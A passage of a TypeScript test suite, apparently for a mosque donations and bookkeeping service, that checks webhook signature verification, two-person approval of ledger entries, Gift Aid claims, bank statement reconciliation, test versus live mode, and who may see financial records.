    expect((await send(NORTH, event)).status).toBe(200);
    expect(await stored(event.id)).toBe(1);
    expect(await told()).toBe(before + 1);
    const { rows } = await h.t.admin.query<{ facts: Json; state: string }>(
      'select facts, state from finance.event where id = $1',
      [event.id],
    );
    expect(rows[0]).toMatchObject({ state: 'waiting', facts: { kind: 'paid', pence: 2600 } });
    expect(JSON.stringify(rows)).not.toMatch(/Payername|payer-secret/);
    // The page said it was paid. The book decides that, so our own answer has not changed.
    expect(
      await count(`finance.gift where session_ref = $1 and status = 'started'`, [pageOf(url).id]),
    ).toBe(1);
  });

  it('is refused without the right signature, and nothing is kept', async () => {
    const { url } = await give({ pence: 2700 });
    const event = await company.pay(pageOf(url).id, { quiet: true });
    const other = company.sign(WEST, event).signature;
    const { body } = company.sign(NORTH, event);
    const raw = (signature: string | null, sent = body, account = NORTH) =>
      h.call('POST', `/v1/payments/${account}/events`, {
        host: 'public',
        body: sent,
        headers: {
          'content-type': 'application/json',
          ...(signature === null ? {} : { 'stripe-signature': signature }),
        },
      });
    expect(await codeOf(raw(other))).toEqual([400, 'not_signed']);
    expect(await codeOf(raw('t=1,v1=00'))).toEqual([400, 'not_signed']);
    expect(await codeOf(raw(null))).toEqual([400, 'invalid_request']);
    const altered = send(NORTH, event, { body: body.replace('2700', '270000') });
    expect(await codeOf(altered)).toEqual([400, 'not_signed']);
    const old = Math.floor(Date.now() / 1000) - 3600;
    expect(await codeOf(send(NORTH, event, { at: old }))).toEqual([400, 'not_signed']);
    expect(await stored(event.id)).toBe(0);
    // Signed well, for an account that is not ours or was never approved.
    expect(await codeOf(raw(other, body, NO_KEY))).toEqual([404, 'not_found']);
    expect(await codeOf(send(NORTH, event, { host: 'staff' }))).toEqual([404, 'not_found']);
    expect((await send(NORTH, event)).status).toBe(200);
    // Here is a key, and the two people have not approved the account yet. They will try again.
    const early = await company.tell(EARLY, 'refund.created', { id: 're_early' }, true);
    expect(await codeOf(send(EARLY, early))).toEqual([404, 'not_found']);
  });

  it('is taken in while giving is off or the mosque is suspended, and so are its refunds', async () => {
    const { url } = await give({ pence: 2800 });
    const paid = await company.pay(pageOf(url).id, { quiet: true });
    const status = (to: string) =>
      h.t.admin.query('update registry.mosque set status = $1 where id = $2', [to, IDS.a1]);
    await status('suspended');
    try {
      expect(
        await codeOf(
          open('/gifts', {
            campaignId: fixture.campaign,
            pence: 500,
            language: 'en',
            giftAid: null,
          }),
        ),
      ).toEqual([403, 'suspended']);
      expect((await send(NORTH, paid)).status).toBe(200);
      const { event } = await company.refund(pageOf(url).id, 2800, { quiet: true });
      expect((await send(NORTH, event)).status).toBe(200);
      expect(await stored(event.id)).toBe(1);
      // The two people can read the book, and change nothing.
      expect((await get('tre', '')).status).toBe(200);
      expect(await codeOf(post('tre', '/claims'))).toEqual([403, 'suspended']);
    } finally {
      await status('listed');
    }
  });

  it('ignores what the book does not need', async () => {
    const event = await company.tell(NORTH, 'customer.created', { id: 'cus_Example' }, true);
    expect((await send(NORTH, event)).status).toBe(200);
    expect(await stored(event.id)).toBe(0);
  });
});

describe('entries by people', () => {
  const out = (over: Json = {}) => ({
    kind: 'payment_out',
    payee: 'Example Food Bank',
    purpose: 'Food parcels in July',
    parts: [{ fundId: fixture.zakat, pence: 1000 }],
    ...over,
  });
  const balance = async (fundId: string) => {
    const funds = (await get('tre', '')).json.funds as Json[];
    return funds.find((f) => f.id === fundId)?.bankPence;
  };

  it('need another person, who says that they gain nothing', async () => {
    const before = Number(await balance(fixture.zakat));
    const entry = await made('both', '/entries', out());
    expect(entry).toMatchObject({ pence: 1000, result: null, mine: true });
    expect(await codeOf(decide('both', 'entry', entry.id, { independent: true }))).toEqual([
      409,
      'another_person',
    ]);
    expect(await codeOf(decide('rev', 'entry', entry.id))).toEqual([409, 'say_independent']);
    expect(await balance(fixture.zakat)).toBe(before);
    await approve('entry', entry.id, { independent: true });
    expect(await balance(fixture.zakat)).toBe(before - 1000);
    expect(await codeOf(decide('rev', 'entry', entry.id, { independent: true }))).toEqual([
      409,
      'already_decided',
    ]);
    const [last] = await itemsOf('tre', '/journal?limit=1');
    expect(last).toMatchObject({
      kind: 'entry',
      source: `entry:${String(entry.id)}`,
      purpose: 'Food parcels in July',
      corrected: false,
      correctable: true,
    });
    expect(last?.lines).toHaveLength(2);
    expect(await itemsOf('tre', '/entries?view=waiting')).toEqual([]);
  });

  it('never spend more than a fund holds at the bank', async () => {
    const held = Number(await balance(fixture.zakat));
    const entry = await made(
      'tre',
      '/entries',
      out({ parts: [{ fundId: fixture.zakat, pence: held + 1 }] }),
    );
    expect(await codeOf(decide('rev', 'entry', entry.id, { independent: true }))).toEqual([
      409,
      'fund_too_little',
    ]);
    await decide('rev', 'entry', entry.id, { result: 'refused', reason: 'Too much' });
    const twice = [
      { fundId: fixture.zakat, pence: 1 },
      { fundId: fixture.zakat, pence: 2 },
    ];
    expect(await codeOf(post('tre', '/entries', out({ parts: twice })))).toEqual([
      400,
      'invalid_request',
    ]);
  });

  it('are corrected once, by an opposite entry that two people make', async () => {
    const [wrong] = await itemsOf('tre', '/journal?limit=1');
    const held = Number(await balance(fixture.zakat));
    const fix = await made('tre', '/entries', {
      kind: 'correction',
      corrects: wrong?.id,
      purpose: 'It was entered twice',
    });
    // The reviewer sees which entry goes away and from which fund, not only a number.
    expect(fix).toMatchObject({
      kind: 'correction',
      pence: 1000,
      parts: [{ fund: { id: fixture.zakat }, pence: 1000 }],
    });
    expect(fix.corrects).toEqual({
      id: wrong?.id,
      kind: 'payment_out',
      payee: 'Example Food Bank',
      purpose: wrong?.purpose,
      bookedOn: wrong?.bookedOn,
    });
    expect(await codeOf(decide('rev', 'entry', fix.id))).toEqual([409, 'say_independent']);
    await approve('entry', fix.id, { independent: true });
    expect(await balance(fixture.zakat)).toBe(held + 1000);
    const [back, first] = await itemsOf('tre', `/journal?limit=2&fundId=${fixture.zakat}`);
    expect(back).toMatchObject({ purpose: 'It was entered twice', correctable: false });
    expect(first).toMatchObject({ id: wrong?.id, corrected: true, correctable: false });
    for (const corrects of [wrong?.id, back?.id])
      expect(
        await codeOf(
          post('tre', '/entries', { kind: 'correction', corrects, purpose: 'Once more' }),
        ),
      ).toEqual([409, 'not_correctable']);
  });

  it('explain a movement that the payment company made by itself, and no other', async () => {
    const { orgId, mosqueId } = siteOf('a1');
    await atSite(h.t.admin, 'a1', async (c) => {
      await c.query(
        `insert into finance.deposit (id, org_id, mosque_id, pence, arrives_on, seen_at) values ('po_open', $1, $2, 800, '2027-07-06', $3)`,
        [orgId, mosqueId, START],
      );
      await c.query(
        `insert into finance.deposit_item (id, org_id, mosque_id, deposit_id, kind, pence, fee_pence, source) values
         ('txn_own', $1, $2, 'po_open', 'other_adjustment', -200, 0, 'item:txn_own'),
         ('txn_refund', $1, $2, 'po_open', 'refund', -1000, 0, 'refund:re_1'),
         ('txn_returned', $1, $2, 'po_open', 'payout_failure', 500, 0, 'deposit_failed:po_first')`,
        [orgId, mosqueId],
      );
    });
    const item = (itemId: string) => ({
      kind: 'provider_item',
      itemId,
      account: 'fees',
      fundId: fixture.general,
      purpose: 'Monthly fee of the payment company',
    });
    const deposits = await itemsOf('tre', '/deposits');
    expect(deposits[0]).toMatchObject({ id: 'po_open', status: 'open', items: 3 });
    expect(deposits[0]?.unknown).toMatchObject([
      { id: 'txn_own', pence: -200, needsPerson: true, prepared: false },
      { id: 'txn_refund', pence: -1000, needsPerson: false },
      { id: 'txn_returned', pence: 500, needsPerson: false },
    ]);
    expect(deposits[1]).toMatchObject({ status: 'posted', unknown: [] });
    expect(await codeOf(post('tre', '/entries', item('txn_refund')))).toEqual([
      409,
      'item_will_come',
    ]);
    expect(await codeOf(post('tre', '/entries', item('txn_nothing')))).toEqual([404, 'not_found']);
    const entry = await made('tre', '/entries', item('txn_own'));
    expect(entry).toMatchObject({
      pence: 200,
      item: { id: 'txn_own', pence: -200, account: 'fees' },
    });
    expect((await itemsOf('rev', '/deposits'))[0]?.unknown).toMatchObject([
      { prepared: true },
      {},
      {},
    ]);
    await approve('entry', entry.id);
    expect((await itemsOf('rev', '/deposits'))[0]?.unknown).toMatchObject([
      { id: 'txn_refund' },
      { id: 'txn_returned' },
    ]);
    expect(await codeOf(post('tre', '/entries', item('txn_own')))).toEqual([409, 'item_explained']);
    const { json } = await get('rev', '/deposits?limit=1');
    const next = await itemsOf('rev', `/deposits?limit=1&cursor=${String(json.nextCursor)}`);
    expect(next.map((d) => d.id)).toEqual(['po_example_a1']);

    // The company tries for three days. After that only a person can say what it was.
    await goTo(new Date(START.getTime() + 3 * DAY));
    expect(await codeOf(post('tre', '/entries', item('txn_refund')))).toEqual([
      409,
      'item_will_come',
    ]);
    await goTo(new Date(START.getTime() + 3 * DAY + 1));
    expect((await itemsOf('tre', '/deposits'))[0]?.unknown).toMatchObject([
      { id: 'txn_refund', needsPerson: true },
      { id: 'txn_returned', needsPerson: true },
    ]);
    expect(await made('tre', '/entries', item('txn_refund'))).toMatchObject({ pence: 1000 });
    // The deposit that came back is still open itself, so its own entry has to come first.
    await atSite(h.t.admin, 'a1', (c) =>
      c.query(
        `insert into finance.deposit (id, org_id, mosque_id, pence, arrives_on, seen_at) values ('po_first', $1, $2, 500, '2027-07-05', $3)`,
        [orgId, mosqueId, START],
      ),
    );
    const now = (await itemsOf('tre', '/deposits')).find((d) => d.id === 'po_open');
    expect(now?.unknown).toMatchObject([
      { cameBack: false },
      { id: 'txn_returned', needsPerson: false, cameBack: true },
    ]);
    const refused = await post('tre', '/entries', item('txn_returned'));
    expect([refused.status, refused.json.code]).toEqual([409, 'item_will_come']);
    expect(refused.json.detail).toMatch(/explain what is still open in that deposit/i);
    // A list that never adds up brings no entry, so then two people may say what it was.
    await unguarded(`update finance.deposit set problem = 'sum' where id = $1`, ['po_first']);
    const later = (await itemsOf('tre', '/deposits')).find((d) => d.id === 'po_open');
    expect(later?.unknown).toMatchObject([{}, { needsPerson: true, cameBack: false }]);
    await unguarded(`delete from finance.deposit where id = $1`, ['po_first']);
    await goTo(START);
  });

  it('say what a message was that did not fit, once', async () => {
    const { orgId, mosqueId } = siteOf('a1');
    await atSite(h.t.admin, 'a1', (c) =>
      c.query(
        `insert into finance.event (id, org_id, mosque_id, account, type, facts, happened_at, received_at, state, problem, handled_at)
         select 'evt_odd' || i, $1, $2, $3, 'refund.created', $4, now(), now(), 'set_aside', 'nothing_to_match', now() from generate_series(1, 2) i`,
        [
          orgId,
          mosqueId,
          NORTH,
          { kind: 'refund', refund: 're_9', payment: null, pence: 500, currency: 'gbp' },
        ],
      ),
    );
    const problems = await itemsOf('rev', '/payment-problems');
    expect(problems.map((p) => p.id).sort()).toEqual(['evt_odd1', 'evt_odd2']);
    expect(problems[0]).toMatchObject({
      problem: 'nothing_to_match',
      pence: 500,
      currency: 'gbp',
      refs: ['re_9'],
    });
    const say = (as: string) =>
      post(as, '/payment-problems/evt_odd1/explanation', {
        explanation: 'A refund from before we began',
      });
    expect(await codeOf(say('rev'))).toEqual([403, 'forbidden']);
    expect((await say('tre')).status).toBe(200);
    expect(await codeOf(say('tre'))).toEqual([409, 'already_explained']);
    const first = await get('rev', '/payment-problems?limit=1');
    expect(first.json.items).toMatchObject([{ id: 'evt_odd2', explanation: null }]);
    const rest = await itemsOf(
      'rev',
      `/payment-problems?limit=1&cursor=${String(first.json.nextCursor)}`,
    );
    expect(rest).toMatchObject([{ id: 'evt_odd1', explainedBy: 'Person tre' }]);
    expect(
      await count('finance.journal where mosque_id = $1 and source like $2', [IDS.a1, '%re_9%']),
    ).toBe(0);
  });
});

describe('Gift Aid', () => {
  it('is claimed once, for the right share of each fund, and names are opened on record', async () => {
    const { reference } = await give({ pence: 4_001, giftAid: giftAid(4_001) });
    const { receiptNo } = await pay(reference);
    const plain = await pay((await give({ pence: 5_000 })).reference);
    const record = await get('rev', `/gifts/${String(receiptNo)}`);
    expect(record.json).toMatchObject({
      pence: 4_001,
      giftAid: { name: 'Mx Sentinelfirst Sentinel-Last', claimed: false },
    });
    expect((await audited('declaration.opened')).at(-1)?.detail).toMatchObject({ receiptNo });
    const opened = (await audited('declaration.opened')).length;
    expect((await get('tre', `/gifts/${String(plain.receiptNo)}`)).json.giftAid).toBeNull();
    expect(await audited('declaration.opened')).toHaveLength(opened);

    const claim = await made('tre', '/claims');
    const total = Number(claim.giftPence);
    expect(claim).toMatchObject({ backPence: 0, asksPence: Math.floor(total / 4), paidPence: 0 });
    expect(claim.shares).toEqual([
      { fund: { id: fixture.general, name: 'General fund' }, pence: claim.asksPence },
    ]);
    expect(await codeOf(post('tre', '/claims'))).toEqual([409, 'claim_waiting']);
    const { json: schedule } = await get('rev', `/claims/${String(claim.id)}/schedule`);
    expect(schedule).toMatchObject({ totalPence: total, backPence: 0 });
    expect(schedule.rows).toHaveLength(Number(claim.gifts));
    expect((schedule.rows as string[][]).at(-1)).toEqual([
      'Mx',
      'Sentinelfirst',
      'Sentinel Last',
      '7 Hidden Lane',
      'ZZ1 1ZZ',
      '',
      '',
      '05/07/27',
      '40.01',
    ]);
    expect((await audited('claim.opened')).at(-1)?.subject).toBe(claim.id);

    const mark = (body: Json) =>
      h.call('PATCH', site(`/claims/${String(claim.id)}`), { as: 'tre', body });
    expect(await codeOf(mark({ sentOn: '2027-07-05' }))).toEqual([409, 'not_approved']);
    await approve('claim', claim.id);
    const received = (pence: number) =>
      made('tre', '/entries', {
        kind: 'gift_aid',
        claimId: claim.id,
        purpose: 'Gift Aid from HMRC',
        parts: [{ fundId: fixture.general, pence }],
      });
    const early = await received(100);
    expect(await codeOf(decide('rev', 'entry', early.id))).toEqual([409, 'claim_not_sent']);
    expect(await codeOf(mark({ sentOn: '2027-07-06' }))).toEqual([409, 'claim_sent_on']);
    expect((await mark({ sentOn: '2027-07-05' })).json).toMatchObject({
      sentOn: '2027-07-05',
      held: false,
    });
    expect((await mark({ held: true })).json).toMatchObject({ sentOn: '2027-07-05', held: true });
    await approve('entry', early.id);
    // Whoever approves it sees what the claim asked for and what HMRC has paid.
    expect((await itemsOf('rev', '/entries?limit=1'))[0]).toMatchObject({
      claim: { id: claim.id, sentOn: '2027-07-05', asksPence: claim.asksPence, paidPence: 100 },
    });
    const much = await received(Number(claim.asksPence) - 99);
    expect(await codeOf(decide('rev', 'entry', much.id))).toEqual([409, 'claim_overpaid']);
    expect((await itemsOf('rev', '/claims'))[0]).toMatchObject({ id: claim.id, paidPence: 100 });
    // Money that was corrected away was not received.
    const [entry] = await itemsOf('tre', '/journal?limit=1');
    const fix = await made('tre', '/entries', {
      kind: 'correction',
      corrects: entry?.id,
      purpose: 'Wrong amount',
    });
    await approve('entry', fix.id, { independent: true });
    expect((await itemsOf('rev', '/claims'))[0]).toMatchObject({ paidPence: 0 });
    expect(await codeOf(post('tre', '/claims'))).toEqual([409, 'claim_empty']);

    // The donor withdraws, so the next claim gives it back.
    const withdraw = (no: number) => post('tre', `/gifts/${String(no)}/gift-aid-withdrawal`);
    expect(await codeOf(post('rev', `/gifts/${String(receiptNo)}/gift-aid-withdrawal`))).toEqual([
      403,
      'forbidden',
    ]);
    expect((await withdraw(receiptNo)).json.giftAid).toMatchObject({
      claimed: true,
      withdrawnAt: START.toISOString(),
    });
    expect((await withdraw(receiptNo)).status).toBe(200);
    expect(await audited('declaration.withdrawn')).toHaveLength(1);
    expect(await codeOf(withdraw(plain.receiptNo))).toEqual([404, 'not_found']);
    expect(await codeOf(withdraw(99_999))).toEqual([404, 'not_found']);
    expect((await open('/gifts/status', { reference })).json.giftAid).toMatchObject({
      withdrawnAt: START.toISOString(),
    });
    const next = await made('tre', '/claims');
    expect(next).toMatchObject({ gifts: 0, backPence: 4_001, asksPence: -1000 });
    await decide('rev', 'claim', next.id, { result: 'refused', reason: 'Only a test' });
  });
});

describe('a bank statement', () => {
  const day = (d: number) => `2027-07-0${String(d)}`;

  it('is closed by two people, when every line and every entry has an answer', async () => {
    const [open] = await itemsOf('tre', '/statements');
    expect(open).toMatchObject({ id: fixture.statement, state: 'matching', openLines: 0 });
    // Entries since the fixture are not on it, so it cannot be ready.
    const at = `/statements/${fixture.statement}`;
    const move = (as: string, to: string) => post(as, `${at}/state`, { to });
    expect(open).toMatchObject({ gap: 'statement_entries_open' });
    expect(await codeOf(move('tre', 'ready'))).toEqual([409, 'statement_entries_open']);
    const explain = (as: string, journalId: unknown, explanation = 'Still on its way') =>
      h.call('PUT', site(`${at}/entries/${String(journalId)}`), { as, body: { explanation } });
    const waiting = await itemsOf('tre', `${at}/entries`);
    expect(waiting.length).toBeGreaterThan(Number(open?.openEntries));
    expect(waiting[0]).toMatchObject({ kind: 'entry', explanation: 'Not at the bank yet' });
    // Only what has words counts as explained.
    const said = waiting.filter((w) => w.explanation !== null);
    expect(said.length).toBeLessThan(waiting.length);
    expect(open?.explained).toMatchObject({ entries: said.length });
    for (const e of waiting.filter((w) => w.explanation === null))
      expect((await explain('tre', e.journalId)).status).toBe(200);
    expect(await codeOf(explain('rev', waiting[0]?.journalId))).toEqual([403, 'forbidden']);
    expect(await codeOf(explain('tre', IDS.a1))).toEqual([404, 'not_found']);
    for (const nothing of [
      'xxx',
      '...',
      '12 34',
      '\u200b\u200b \u200b\u200b',
      '\u2060\u2060 \u2060\u2060',
    ])
      expect(await codeOf(explain('tre', waiting[0]?.journalId, nothing)), nothing).toEqual([
        400,
        'invalid_request',
      ]);

    // Somebody who is treasurer and reviewer explains one of them, so another person has to check.
    const one = waiting.at(-1);
    expect((await explain('both', one?.journalId, 'It arrives next week')).status).toBe(200);
    expect((await itemsOf('rev', `${at}/entries`)).at(-1)).toMatchObject({
      explainedBy: 'Person both',
    });
    await move('tre', 'ready');
    const seen = (as: string) => get(as, at).then((r) => r.json);
    const { workedBy, explained, bookPence } = await seen('rev');
    expect(workedBy).toEqual(expect.arrayContaining(['Person tre', 'Person both']));
    expect(explained).toEqual({
      lines: 0,
      linesPence: 0,
      linesOutPence: 0,
      entries: waiting.length,
      entriesPence: waiting.reduce((sum, w) => sum + Number(w.pence), 0),
      // Apart, because £5,000 in and £5,000 out would look like nothing.
      entriesOutPence: waiting.reduce((sum, w) => sum + Math.max(0, -Number(w.pence)), 0),
    });
    const lastDay = `account = 'bank' and journal_id in (select id from finance.journal where booked_on <= $1)`;
    const { rows } = await h.t.admin.query<{ n: string }>(
      `select sum(pence) as n from finance.line where mosque_id = $2 and ${lastDay}`,
      [open?.toOn, IDS.a1],
    );
    expect(bookPence).toBe(Number(rows[0]?.n));
    expect([(await seen('both')).mine, (await seen('rev')).mine]).toEqual([true, false]);
    expect(await codeOf(decide('both', 'statement', fixture.statement))).toEqual([
      409,
      'another_person',
    ]);
    await move('tre', 'matching');

    const note = { note: 'The second line is not the payment to the food bank' };
    expect(await codeOf(post('rev', `${at}/return`, note))).toEqual([409, 'statement_not_ready']);
    expect(await codeOf(decide('rev', 'statement', fixture.statement))).toEqual([
      409,
      'statement_not_ready',
    ]);
    expect((await move('tre', 'ready')).json).toMatchObject({
      state: 'ready',
      gap: null,
      openEntries: 0,
    });
    expect(await codeOf(explain('tre', waiting[0]?.journalId))).toEqual([409, 'statement_locked']);
    expect((await post('rev', `${at}/return`, note)).json).toMatchObject({
      state: 'matching',
      ...note,
    });
    await move('tre', 'ready');
    expect((await move('tre', 'matching')).json).toMatchObject({ state: 'matching', ...note });
    await move('tre', 'ready');
    await approve('statement', fixture.statement);
    expect((await get('tre', at)).json).toMatchObject({
      state: 'approved',
      reviewedBy: 'Person rev',
      gap: null,
    });
    for (const to of ['matching', 'dropped'])
      expect(await codeOf(move('tre', to))).toEqual([409, 'statement_locked']);
    // What was open that day stays readable.
    expect((await itemsOf('rev', `${at}/entries`)).length).toBe(waiting.length);
  });

  it('continues the one before, and shows which entries a line could be', async () => {
    await goTo(new Date(START.getTime() + 2 * DAY));
    const input = {
      fromOn: day(6),
      toOn: day(7),
      openingPence: 9_700,
      closingPence: 9_700 - 4_000 + 55,
      rows: [
        { on: day(6), text: 'FASTER PAYMENT EXAMPLE CHARITY', pence: -4_000 },
        { on: day(7), text: 'INTEREST', pence: 55 },
      ],
    };
    const enter = (over: Json) => codeOf(post('tre', '/statements', { ...input, ...over }));
    expect(await enter({ toOn: day(5) })).toEqual([422, 'invalid_days']);
    expect(await enter({ toOn: day(6) })).toEqual([422, 'line_day']);
    expect(await enter({ toOn: day(8) })).toEqual([409, 'statement_future']);
    expect(await enter({ rows: [{ on: day(6), text: 'x', pence: 0 }] })).toEqual([
      400,
      'invalid_request',
    ]);
    const wrong = await made('tre', '/statements', { ...input, openingPence: 1 });
    expect(wrong).toMatchObject({ gap: 'statement_not_next', lines: 2, openLines: 2 });
    expect(await enter({})).toEqual([409, 'statement_open']);
    expect(
      (await post('tre', `/statements/${String(wrong.id)}/state`, { to: 'dropped' })).json,
    ).toMatchObject({
      state: 'dropped',
      gap: null,
    });

    const { id } = await made('both', '/statements', input);
    const at = `/statements/${String(id)}`;
    const workedBy = async () => ((await get('rev', at)).json.workedBy as string[]).sort();
    const [paid, interest] = await itemsOf('tre', `${at}/lines`);
    expect(paid?.could).toMatchObject([
      { kind: 'entry', label: 'Example Charity: Zakat paid out', bookedOn: day(5) },
    ]);
    expect(interest?.could).toEqual([]);
    const answer = (line: Json | undefined, body: Json, as = 'tre') =>
      h.call('PUT', site(`${at}/lines/${String(line?.id)}`), { as, body });
    const [match] = paid?.could as Json[];
    expect(await codeOf(answer(interest, { journalId: match?.journalId }))).toEqual([
      409,
      'match_amount',
    ]);
    expect(await codeOf(answer(paid, { journalId: match?.journalId }, 'rev'))).toEqual([
      403,
      'forbidden',
    ]);
    expect((await answer(paid, { journalId: match?.journalId })).json).toMatchObject({
      openLines: 1,
    });
    expect((await answer(interest, { explanation: 'Interest from the bank' })).json).toMatchObject({
      openLines: 0,
    });
    expect(await itemsOf('tre', `${at}/lines?view=open`)).toEqual([]);
    expect(await itemsOf('rev', `${at}/lines?view=explained`)).toMatchObject([
      { text: 'INTEREST', explanation: 'Interest from the bank', answeredBy: 'Person tre' },
    ]);
    expect((await get('rev', at)).json.explained).toMatchObject({ lines: 1, linesPence: 55 });
    expect((await itemsOf('rev', `${at}/lines?limit=1`))[0]).toMatchObject({
      match: { journalId: match?.journalId },
      could: [],
    });
    // One person entered it and another answered its lines.
    expect(await workedBy()).toEqual(['Person both', 'Person tre']);
    // A third person only marks it ready, and has worked on it by that.
    await h.person('third', [{ role: 'treasurer', at: 'a1' }]);
    for (const e of await itemsOf('tre', `${at}/entries`))
      if (e.explanation === null)
        await h.call('PUT', site(`${at}/entries/${String(e.journalId)}`), {
          as: 'tre',
          body: { explanation: 'Still on its way' },
        });
    const ready = await post('third', `${at}/state`, { to: 'ready' });
    expect(ready.status, ready.text).toBe(200);
    expect(await workedBy()).toEqual(['Person both', 'Person third', 'Person tre']);
    await post('tre', `${at}/state`, { to: 'matching' });
    expect((await answer(paid, { open: true })).json).toMatchObject({ openLines: 1 });
    expect((await get('tre', at)).json).toMatchObject({ gap: 'statement_lines_open' });
    // What is booked after its last day is not in the total of an earlier statement.
    const total = async () =>
      (await get('tre', `/statements/${fixture.statement}`)).json.bookPence as number;
    const before = await total();
    const later = await made('tre', '/entries', {
      kind: 'payment_out',
      payee: 'Example Food Bank',
      purpose: 'Food parcels in July',
      parts: [{ fundId: fixture.zakat, pence: 1 }],
    });
    await approve('entry', later.id, { independent: true });
    expect(await total()).toBe(before);
    await goTo(START);
  });
});

describe('a book that was made in test mode, on a platform that is live now', () => {
  let live: Awaited<ReturnType<typeof createApp>>;
  const ask = async (as: string | null, method: 'GET' | 'POST', path: string, body?: Json) => {
    const host = as ? 'staff.localhost:3000' : 'localhost:3000';
    const res = await live
      .getHttpAdapter()
      .getInstance()
      .inject({
        method,
        url: as ? site(path) : `/v1/public/mosques/example-north${path}`,
        remoteAddress: ip,
        headers: {
          host,
          origin: `http://${host}`,
          ...key(),
          ...(as ? { cookie: `__Host-staff=${as}`, 'x-csrf-token': csrfToken(as) } : {}),
        },
        ...(body ? { payload: body } : {}),
      });
    return { status: res.statusCode, json: res.json<Json>() };
  };
  beforeAll(async () => {
    live = await createApp(
      {
        ...h.config,
        PAYMENTS_MODE: 'live',
        // Built from parts, so that no scanner takes them for keys. The account is the same one.
        PAYMENTS: {
          [NORTH]: { key: `rk_${'live'}_Example0000001`, webhook: `whsec_${'E'.repeat(14)}` },
        },
        PAYMENTS_STAND_IN: undefined,
      },
      { now: () => h.now(), strictResponses: true, logStream: { write: () => undefined } },
    );
  });
  afterAll(() => live.close());

  it('stays a rehearsal: its receipts say so, and nobody can give to it', async () => {
    const { reference } = await give({ pence: 5000, giftAid: giftAid(5000) });
    await pay(reference);
    expect((await ask(null, 'POST', '/gifts/status', { reference })).json).toMatchObject({
      state: 'paid',
      test: true,
    });
    expect((await ask(null, 'GET', '/giving')).json).toMatchObject({ test: false, charity: null });
    expect(
      await codeOf(
        ask(null, 'POST', '/gifts', {
          campaignId: fixture.campaign,
          pence: 500,
          language: 'en',
          giftAid: null,
        }),
      ),
    ).toEqual([409, 'giving_closed']);
    expect((await ask('tre', 'GET', '')).json).toMatchObject({
      test: false,
      bookTest: true,
      charity: { test: true, connected: false },
    });
  });

  it('sends nothing to HMRC and pays nothing out', async () => {
    const claim = await made('tre', '/claims');
    const entry = await made('tre', '/entries', {
      kind: 'payment_out',
      payee: 'Example Food Bank',
      purpose: 'Food parcels in July',
      parts: [{ fundId: fixture.zakat, pence: 1 }],
    });
    const yes = (what: string, id: unknown) =>
      ask('rev', 'POST', '/decisions', { what, id, result: 'approved', independent: true });
    const no = [409, 'other_mode'];
    expect(await codeOf(ask('rev', 'GET', `/claims/${String(claim.id)}/schedule`))).toEqual(no);
    expect(await codeOf(yes('claim', claim.id))).toEqual(no);
    expect(await codeOf(yes('entry', entry.id))).toEqual(no);
    const refused = { result: 'refused', reason: 'Only a rehearsal' };
    for (const [what, id] of [
      ['claim', claim.id],
      ['entry', entry.id],
    ])
      expect((await ask('rev', 'POST', '/decisions', { what, id, ...refused })).status).toBe(200);
    expect(await codeOf(ask('tre', 'POST', '/claims'))).toEqual(no);
    expect(
      await codeOf(
        ask('tre', 'POST', '/entries', {
          kind: 'payment_out',
          payee: 'Example Food Bank',
          purpose: 'Food parcels in July',
          parts: [{ fundId: fixture.zakat, pence: 1 }],
        }),
      ),
    ).toEqual(no);
  });

  it('never becomes a real one', async () => {
    const { charity } = (await ask('tre', 'GET', '')).json as { charity: Json };
    const same = ['legalName', 'register', 'registerNumber', 'hmrcRef', 'providerAccount'];
    const real = await ask('tre', 'POST', '/charities', {
      ...Object.fromEntries(same.map((k) => [k, charity[k]])),
      bankEnding: '1234',
      authority: 'Minutes of 1 July 2027, item 4 (fictional)',
    });
    expect([real.status, real.json.test], JSON.stringify(real.json)).toEqual([201, false]);
    const id = real.json.id;
    expect(
      await codeOf(ask('rev', 'POST', '/decisions', { what: 'charity', id, result: 'approved' })),
    ).toEqual([409, 'other_mode']);
    // A charity that nobody has approved says nothing about the book.
    expect(await codeOf(ask('tre', 'POST', '/claims'))).toEqual([409, 'other_mode']);
    await decide('rev', 'charity', id, { result: 'refused', reason: 'Only a rehearsal' });
  });

  it('takes no message for the account that was entered in test mode', async () => {
    const told = await company.tell(NORTH, 'refund.created', { id: 're_rehearsal' }, true);
    // Signed well, and said to be real money. The mode of the account is all that is wrong.
    const event = { ...told, livemode: true };
    const { body, signature } = company.sign(NORTH, event, { secret: `whsec_${'E'.repeat(14)}` });
    const res = await live
      .getHttpAdapter()
      .getInstance()
      .inject({
        method: 'POST',
        url: `/v1/payments/${NORTH}/events`,
        headers: {
          host: 'localhost:3000',
          'content-type': 'application/json; charset=utf-8',
          'stripe-signature': signature,
        },
        payload: body,
      });
    expect([res.statusCode, res.json<Json>().code]).toEqual([404, 'not_found']);
    expect(await count('finance.event where id = $1', [event.id])).toBe(0);
  });

  it('goes by the charity that was approved last', async () => {
    // An older one for real money. Only a book that was still empty could have moved on from it.
    const older = '01890000-0000-7000-8000-00000000f001';
    const copied = [
      'org_id',
      'mosque_id',
      'legal_name',
      'register',
      'register_number',
      'hmrc_ref',
      'provider_account',
      'bank_ending',
      'authority',
      'prepared_by',
      'prepared_at',
      'reviewed_by',
      'result',
    ].join();
    await unguarded(
      `insert into finance.recipient (${copied}, id, test, reviewed_at, ended_at)
       select ${copied}, $1, false, reviewed_at - interval '1 day', reviewed_at
       from finance.recipient where mosque_id = $2 and result = 'approved' and ended_at is null`,
      [older, IDS.a1],
    );
    try {
      expect((await ask('tre', 'GET', '')).json).toMatchObject({ test: false, bookTest: true });
      expect(await codeOf(ask('tre', 'POST', '/claims'))).toEqual([409, 'other_mode']);
    } finally {
      await unguarded('delete from finance.recipient where id = $1', [older]);
    }
  });
});

describe('who sees money', () => {
  it('is only the treasurer and the reviewer of that mosque', async () => {
    for (const path of [
      '',
      '/journal',
      '/deposits',
      '/claims',
      '/gifts/1',
      `/claims/${fixture.claim}/schedule`,
    ])
      for (const who of ['admin', 'central'])
        expect(await codeOf(get(who, path))).toEqual([403, 'forbidden']);
    // Somebody else's numbers open nothing at their own mosque.
    for (const [method, path, body] of [
      ['GET', `/claims/${fixture.claim}/schedule`, undefined],
      ['GET', `/statements/${fixture.statement}`, undefined],
      ['POST', `/campaigns/${fixture.campaign}/stop`, undefined],
      ['POST', `/funds/${fixture.zakat}/closure`, undefined],
      ['POST', '/decisions', { what: 'fund', id: fixture.zakat, result: 'approved' }],
    ] as const)
      expect(
        await codeOf(
          h.call(method, site(path, IDS.b1), { as: 'central', ...(body ? { body } : {}) }),
        ),
        path,
      ).toEqual([404, 'not_found']);
  });

  it('needs a recent sign-in to approve', async () => {
    h.advance(20 * MINUTE);
